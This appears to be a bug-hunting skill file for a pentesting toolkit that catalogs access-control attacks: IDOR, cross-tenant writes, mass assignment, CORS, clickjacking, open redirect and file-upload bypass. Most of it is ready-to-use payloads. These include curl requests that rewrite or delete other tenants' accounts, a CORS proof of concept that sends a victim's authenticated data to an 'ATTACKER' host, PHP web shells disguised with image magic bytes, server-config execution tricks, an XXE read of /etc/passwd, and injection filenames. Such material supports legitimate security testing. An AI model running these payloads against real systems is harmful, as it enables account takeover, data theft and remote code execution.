---
name: access-control
author: Bulletdev
description: Access control bypass techniques (IDOR, cross-tenant, mass assignment, CORS, clickjacking, open redirect, file upload) with validated methods from AnarCry knowledge base.
---

# Access Control Bypass

Techniques for identifying and exploiting broken access control, including object-level authorization failures, cross-tenant isolation breaks, parameter binding abuse, cross-origin policy misconfigurations, UI redress attacks, URL redirect manipulation, and file upload restrictions bypass.

**When to use:** endpoints expose user-controlled identifiers (IDs, UUIDs, tenant refs); API accepts JSON/form bodies for create/update operations; application uses CORS with credentials; pages lack frame protection headers; redirect parameters are present; file upload functionality exists.

> Deeper technical detail, CVEs, real-world cases, and false positive indicators are in `references/`.

---

## 1. IDOR (Insecure Direct Object Reference)

> **CWE-639 | MEDIUM-CRITICAL depending on read/write**

IDOR exists when the backend serves or modifies an object based on a user-supplied identifier without verifying ownership.

### Detection Indicators

- Endpoints with numeric IDs, UUIDs, or base64-encoded refs in URL/body/query
- GET returns data belonging to another user when ID is swapped
- PUT/PATCH/DELETE succeeds on another user's object
- GraphQL `node(id:)` queries resolve cross-user objects

### IDOR Bypass Techniques

**Method switching** - GET may be protected while PUT/PATCH/DELETE is not:

```http
GET /api/users/1002       -> 403
PATCH /api/users/1002     -> 200 (unprotected)
DELETE /api/users/1002    -> 200 (unprotected)
```

**ID format manipulation:**

```http
GET /api/users/1002
GET /api/users/VXNlcjoxMDAy          (base64)
GET /api/users/../admin
GET /api/users/1002%2f..%2fadmin
```

**Batch/export endpoints** - often skip per-item ownership checks:

```http
POST /api/export {"ids":[1001,1002,1003]}
GET /api/invoices?ids=1001,1002,1003
```

**API version bypass:**

```http
GET /api/v1/users/1002    (old version, fewer checks)
GET /internal/users/1002  (internal endpoint exposed)
```

**GraphQL:**

```graphql
{ node(id:"VXNlcjoxMDAy") { ... on User { email role } } }
```

**Parameter injection** - offer ID even when the app does not ask:

```http
GET /api/profile?user_id=VICTIM
POST /api/profile {"user_id": "VICTIM"}
```

### IDOR Hunting Steps

1. Create two accounts (attacker + victim); if the app has privilege levels, create one per level
2. Map all endpoints that return or modify data by ID (profile, messages, invoices, uploads, settings)
3. Capture requests with proxy; identify ID parameters in URL, query, body, headers, cookies
4. Swap victim IDs into attacker requests; test all HTTP methods
5. For encoded IDs: decode (base64, URL encoding) and predict patterns; for hashed IDs, check if exposed elsewhere
6. Test across API versions and in GraphQL when REST is protected
7. Check export, report, print, and download endpoints for batch IDOR

### IDOR Validation

- Confirm the response contains data belonging to another user (not the authenticated user's own data echoed back)
- For blind IDOR: verify via side effects (email change, deletion, status change) rather than response body
- Rule out public data and intentionally shared resources

> Full reference: `references/idor.md`

---

## 2. Cross-Tenant IDOR

> **CWE-639 | HIGH**

Breaks tenant isolation in multi-tenant apps. Authenticated user from Tenant A accesses resources of Tenant B by swapping identifiers.

### CrossTenant Bypass Techniques

**Cross-tenant write with two tokens:**

```bash
curl -X PUT -H 'Authorization: Bearer <TOKEN_TENANT_A>' \
     'https://TARGET/api/v1/users/TENANT_B_USER_ID' \
     -d '{"email":"attacker@evil.com","role":"admin"}'
```

**Cross-tenant DELETE:**

```bash
curl -X DELETE -H 'Authorization: Bearer <TOKEN_TENANT_A>' \
     'https://TARGET/api/v1/users/TENANT_B_USER_ID'
```

**Sequential ID probing:**

```bash
curl -H 'Authorization: Bearer <TOKEN>' 'https://TARGET/api/me'
# Note user ID, then try adjacent IDs
curl -X PUT -H 'Authorization: Bearer <TOKEN>' \
     'https://TARGET/api/v1/users/<MY_ID+1>' \
     -d '{"name":"CrossTenantTest"}'
```

### Key Endpoints

`/api/v1/users/`, `/api/v1/organization`, `/api/v1/tenants/`, `/api/v1/accounts/`, `/api/v1/settings`, `/api/v1/resources/`

### CrossTenant Validation

- Confirm the modified/accessed resource belongs to a different tenant (check tenant_id in JWT claims)
- Confirm isolation should exist (the app is multi-tenant by design)

> Full reference: `references/idor_cross_tenant.md`

---

## 3. Mass Assignment

> **CWE-915 | HIGH-CRITICAL**

Backend binds all client-supplied fields to the internal object without an allowlist, letting the attacker set `role`, `is_admin`, `verified`, `balance`, `owner_id` and other sensitive attributes.

### MassAssign Payloads

**Privilege escalation:**

```json
{"email":"user@example.com","password":"Pass123!","role":"admin"}
{"email":"user@example.com","isAdmin":true,"permissions":["*"]}
```

**Verification bypass:**

```json
{"email":"user@example.com","emailVerified":true,"phoneVerified":true}
{"2fa_enabled":false,"verified":true}
```

**Financial manipulation:**

```json
{"name":"User","balance":999999,"plan":"enterprise","credits":100000}
{"price":0,"discount":100}
```

**Ownership hijack:**

```json
{"name":"User","ownerId":"123","tenantId":"other-tenant"}
```

**Internal fields:**

```json
{"status":"active","deletedAt":null,"isAdmin":true,"createdAt":"2020-01-01"}
```

### Bypass Variants

**Nested objects:**

```json
{"user":{"email":"user@example.com","role":"admin"}}
{"profile":{"user":{"role":"admin"}}}
```

**Case/alias variations:**

```json
{"Role":"admin","IS_ADMIN":true,"is_admin":1,"role_id":1}
```

**Prototype pollution (Node.js):**

```json
{"__proto__":{"isAdmin":true}}
{"constructor":{"prototype":{"isAdmin":true}}}
```

**Allowlist bypass strategies:**

- Undocumented fields found via GraphQL introspection or OpenAPI
- `role` vs `roles` vs `roleId` vs `permissions`
- Nested object when root DTO is allowlisted
- PATCH partial update accepting extra fields
- Different content types: JSON vs form-urlencoded vs multipart vs XML

### MassAssign Hunting Steps

1. Create accounts at different privilege levels
2. Map all POST/PUT/PATCH endpoints that accept bodies
3. Inspect API schema (OpenAPI, GraphQL introspection) for hidden fields
4. Add extra fields (`role`, `is_admin`, `verified`, `balance`) to captured requests
5. Test case variants and aliases
6. Verify with GET whether the field actually changed
7. Test across HTTP methods and older API versions

> Full reference: `references/mass_assignment.md`

---

## 4. CORS Misconfiguration

> **CWE-942 | HIGH**

Permissive cross-origin policy allows attacker-controlled sites to read authenticated responses and perform actions on behalf of the victim.

### CORS Detection

Send requests with manipulated Origin headers:

```bash
# Basic origin reflection
curl -s -D - https://TARGET/api/me \
  -H 'Origin: https://evil.com' \
  -H 'Cookie: session=<cookie>' | grep -i 'access-control'

# Null origin
curl -s -D - https://TARGET/api/me -H 'Origin: null'

# Subdomain tricks
curl -s -D - https://TARGET/api/me -H 'Origin: https://evil.target.com'
curl -s -D - https://TARGET/api/me -H 'Origin: https://target.com.evil.com'
curl -s -D - https://TARGET/api/me -H 'Origin: https://eviltarget.com'
curl -s -D - https://TARGET/api/me -H 'Origin: https://target.com@evil.com'
curl -s -D - https://TARGET/api/me -H 'Origin: http://target.com'
```

### Exploitable Conditions

- `Access-Control-Allow-Origin` reflects the sent Origin AND `Access-Control-Allow-Credentials: true`
- `ACAO: null` with `ACAC: true` (exploitable via sandboxed iframe)
- Weak regex validation allowing `target.com.evil.com`, `eviltarget.com`, or `target.com@evil.com`
- Missing `Vary: Origin` header (enables cache poisoning of CORS responses)

### CORS PoC Template

```html
<script>
fetch('https://TARGET/api/me', {
  method: 'GET',
  credentials: 'include'
})
.then(r => r.text())
.then(d => fetch('https://ATTACKER/log?d=' + encodeURIComponent(d)));
</script>
```

### Escalation

- Combine with subdomain takeover for trusted-subdomain CORS bypass
- Combine with XSS on a trusted subdomain for full SOP bypass
- Target endpoints returning tokens, API keys, or session data
- Check for `Vary: Origin` missing to amplify via CDN cache poisoning

> Full reference: `references/cors_misconfiguration.md`

---

## 5. Clickjacking

> **CWE-1021 | HIGH**

Application can be loaded inside an iframe on attacker-controlled domains due to missing `X-Frame-Options` and `Content-Security-Policy: frame-ancestors` headers.

### Clickjack Detection

Check response headers for frame protection:

```bash
curl -s -D - https://TARGET/ | grep -iE 'x-frame-options|frame-ancestors'
```

If both are absent, the page is frameable.

### Clickjack PoC Template

```html
<html>
<head><title>Clickjacking PoC</title></head>
<body>
<h1>Click the button below</h1>
<iframe src="https://TARGET/"
  style="opacity:0.0001;position:absolute;top:0;left:0;width:100%;height:100%;z-index:2;">
</iframe>
<button style="position:relative;z-index:1;">Click me for a prize!</button>
</body>
</html>
```

### Clickjack Bypass Techniques

**Sandbox attribute to defeat JS frame-busting:**

```html
<iframe src="https://TARGET/" sandbox="allow-forms allow-same-origin"></iframe>
```

**Double framing:**

```html
<iframe src="https://ATTACKER/frame2.html"></iframe>
<!-- frame2.html: <iframe src="https://TARGET/"></iframe> -->
```

**Drag-and-drop data exfiltration:**

```html
<div draggable="true" ondragstart="event.dataTransfer.setData('text/plain','evil')">
  Drag this
</div>
<iframe src="https://TARGET/settings"></iframe>
```

### High-Impact Targets

- Wallet connection flows, one-click transfers, transaction approval
- Account settings changes (email, password, 2FA toggle)
- Form submissions with pre-filled fields

> Full reference: `references/clickjacking.md`

---

## 6. Open Redirect

> **CWE-601 | MEDIUM (escalates when chained)**

Redirect parameter accepts arbitrary external destinations, enabling phishing, OAuth token theft, and domain-trust bypass.

### Common Parameters

`url`, `next`, `return`, `redirect`, `returnTo`, `dest`, `destination`, `continue`, `target`, `rurl`, `u`, `link`, `out`, `go`, `checkout_url`, `redirect_uri`

### Redirect Payloads

**Direct external:**

```text
?url=https://evil.com
?next=//evil.com
?redirect=////evil.com
```

**Validation bypass:**

```text
?url=https://target.com@evil.com
?url=https://target.com.evil.com
?url=https://evil.com#target.com
?url=https://evil.com?target.com
?url=https://target.com%2f@evil.com
?url=https://target.com:443@evil.com
?url=\/\/evil.com
?url=%2f%2fevil.com
?url=%252f%252fevil.com
```

**Encoding tricks:**

```text
?url=https://target.com/cb/../../evil
?url=https://target.com/cb%2f..%2f..%2fevil
```

**Protocol abuse:**

```html
?url=javascript:alert(document.domain)
?url=data:text/html,<script>alert(1)</script>
```

**Unicode/IDN:**

```text
?url=https://target.com%E3%80%82evil.com
```

### Escalation Chains

- Open redirect + OAuth `redirect_uri` = authorization code/token theft
- Open redirect + SSRF with follow redirects = internal network access
- Open redirect + cache poisoning = cached redirect to attacker site
- Open redirect in trusted domain = bypass domain allowlists in webhooks/integrations

> Full reference: `references/open_redirect.md`

---

## 7. File Upload Bypass

> **CWE-434 | HIGH-CRITICAL**

Insufficient upload validation allows files with executable extensions, spoofed content types, or manipulated magic bytes, leading to RCE when the file is served by the web server.

### Extension Bypass

```text
shell.php.jpg
shell.php%00.jpg
shell.PhP
shell.phtml
shell.php5
shell.php7
shell.shtml
shell.asa
shell.cer
shell.php.
shell.php...
shell.aspx:.jpg          (NTFS ADS on IIS/Windows)
```

### Content-Type Spoofing

```http
Content-Type: image/jpeg    (with PHP content)
Content-Type: image/png     (with PHP content)
Content-Type: image/gif     (with PHP content)
```

### Magic Bytes + Payload

```php
GIF89a<?php system($_GET['c']); ?>
\x89PNG\r\n\x1a\n<?php system($_GET['c']); ?>
\xFF\xD8\xFF\xE0<?php system($_GET['c']); ?>
```

### Configuration File Bypass

```apache
# .htaccess (Apache) - makes .jpg execute as PHP
AddType application/x-httpd-php .jpg
```

```xml
<!-- web.config (IIS) -->
<handlers>
  <add name="x" path="*.jpg" verb="*" modules="IsapiModule"
    scriptProcessor="%windir%\Microsoft.NET\Framework64\v4.0.30319\aspnet_isapi.dll" />
</handlers>
```

### Filename Injection

```sql
XSS:   '"><img src=x onerror=alert(document.domain)>.php
SQLi:  poc.js'(select*from(select(sleep(20)))a)+'.jpg
LFI:   ../../../tmp/shell.php
```

### SVG Attacks

```xml
<!-- XSS -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>

<!-- XXE -->
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

### Zip Slip (Directory Traversal via Archive)

When the app extracts uploaded archives, craft entries with `../` in filenames to write outside the target directory.

### Upload Hunting Steps

1. Identify all upload endpoints (profile photo, attachments, imports, document uploads)
2. Test extension bypass variants for the target stack (PHP/JSP/ASPX)
3. Test content-type spoofing with executable content
4. Test magic byte prepending
5. If upload succeeds, attempt to access the file directly to trigger execution
6. Test SVG upload for XSS/XXE
7. Test filename injection if filenames are reflected or stored
8. Check if .htaccess or web.config can be uploaded

> Full reference: `references/file_upload_bypass.md`

---

## General Hunting Workflow

1. **Map attack surface:** identify all endpoints with IDs, create/update bodies, redirect params, upload forms, and frameable pages
2. **Prioritize:** write-based IDOR and mass assignment on privileged fields have the highest impact
3. **Test with two accounts:** always use attacker + victim accounts at different privilege levels
4. **Chain findings:** IDOR + mass assignment, open redirect + OAuth, CORS + subdomain takeover, clickjacking + sensitive actions
5. **Verify before reporting:** confirm the finding is not a false positive (public data, ignored fields, proper 403/404)
6. **Document evidence:** capture requests, responses, and the security impact for each finding
